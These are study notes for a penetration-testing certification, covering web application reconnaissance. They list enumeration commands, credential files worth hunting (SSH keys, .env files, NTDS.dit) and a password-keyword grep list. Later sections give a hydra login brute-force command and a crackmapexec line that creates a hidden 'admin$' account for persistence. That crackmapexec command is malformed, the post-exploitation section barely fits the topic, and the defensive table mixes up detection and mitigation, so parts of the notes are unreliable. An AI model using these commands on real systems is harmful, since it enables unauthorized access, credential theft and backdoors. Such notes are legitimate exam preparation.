```markdown
---
tags:
  - cpts
  - penetration-testing
  - web-application-information-gathering
date: "2023-10-05"
status: complete
difficulty: intermediate
---

# Web Application Information Gathering

> **🎯 Objective:** To gather comprehensive information about a target's web applications and underlying technologies.

---

## 📋 Overview

Web Application Information Gathering is a specialized phase of reconnaissance that focuses on the application layer to identify technologies, frameworks, hidden files, parameters, and potential attack vectors. This guide covers subdomain enumeration, DNS discovery, technology stack identification, directory/file enumeration, virtual host discovery, parameter discovery, API enumeration, web crawling/spidering, search engine discovery, web archives analysis, automated reconnaissance, and security considerations.

**Key Concepts:**
- Subdomain Enumeration
- Technology Stack Identification
- Directory/File Discovery
- Parameter Discovery
- Search Engine Discovery

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# Quick subdomain enumeration
subfinder -d example.com
assetfinder example.com

# Comprehensive active enumeration
amass enum -active -d example.com -brute
```

### Service-Specific Enumeration
```bash
# Identify web technologies
whatweb https://example.com
curl -I https://example.com

# Directory and file discovery
gobuster dir -u https://example.com -w /usr/share/wordlists/dirb/common.txt

# Parameter discovery
ffuf -u https://example.com/page?FUZZ=value -w parameters.txt
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Outdated web technologies | High risk of exploitation | Critical |
| Missing security headers | Increased vulnerability to attacks | Medium |
| Unprotected API endpoints | Potential data exposure and manipulation | High |
| Weak authentication mechanisms | Easy bypass for attackers | High |

### Misconfiguration Checklist
- [ ] Outdated software versions
- [ ] Insecure file permissions
- [ ] Open ports without proper firewall rules
- [ ] Missing security headers in HTTP responses

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Weak Authentication Mechanisms
```bash
# Brute-forcing login pages
hydra -l admin -P /usr/share/wordlists/rockyou.txt http://example.com/login.php http-post-form="/login.php:username=^USER^&password=^PASS^:Invalid credentials"
```

### Attack Vector 2: Unprotected API Endpoints
```bash
# Exploiting unprotected REST endpoints
curl -X POST https://example.com/api/users -d '{"email":"admin@example.com", "password":"test"}'
```

### Attack Vector 3: Outdated Web Technologies
```bash
# Exploiting known vulnerabilities in outdated software
nmap --script http-vuln-cve2017-5638.nse example.com
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Elevating privileges on compromised systems
sudo -l
whoami && id
```

### Persistence & Lateral Movement
```bash
# Establishing persistence and moving laterally within the network
crackmapexec smb //example.com/Administrator -M psexec -d 10 --command="cmd /c echo 'net user admin$ password /add'"
```

---

## 🗺️ Exam Mental Model

```text
Web Application Information Gathering -> Subdomain Enumeration & DNS Discovery -> Technology Stack Identification -> Directory/File Discovery -> Parameter Discovery -> Search Engine Discovery -> Web Archives Analysis -> Automated Reconnaissance -> Security Considerations
```

> [!SUCCESS] Rule of Thumb for Web Application Information Gathering
> Always start with subdomain enumeration and technology stack identification before diving into detailed content discovery.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Weak authentication mechanisms | Monitor failed login attempts | Implement multi-factor authentication (MFA) |
| Unprotected API endpoints | Use WAF to block unauthorized access | Secure APIs with proper authentication and rate limiting |
| Outdated web technologies | Regularly update software and apply patches | Conduct regular security assessments |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Start reconnaissance with subdomain enumeration.
> 2. Use tools like `whatweb` for technology stack identification.
> 3. Employ directory/file discovery tools such as `gobuster`.
> 4. Monitor and secure API endpoints to prevent data exposure.

---

## 🔗 Related Topics

- [[Infrastructure Enumeration]]
- [[Service-Specific Enumeration]]
- [[Database Enumeration]]
- [[Remote Management]]

---

## 🧪 Practice

- [ ] HTB Room: Web Application Reconnaissance
- [ ] CTF Challenge: Information Gathering
- [ ] Reproduce exploit manually without tools
```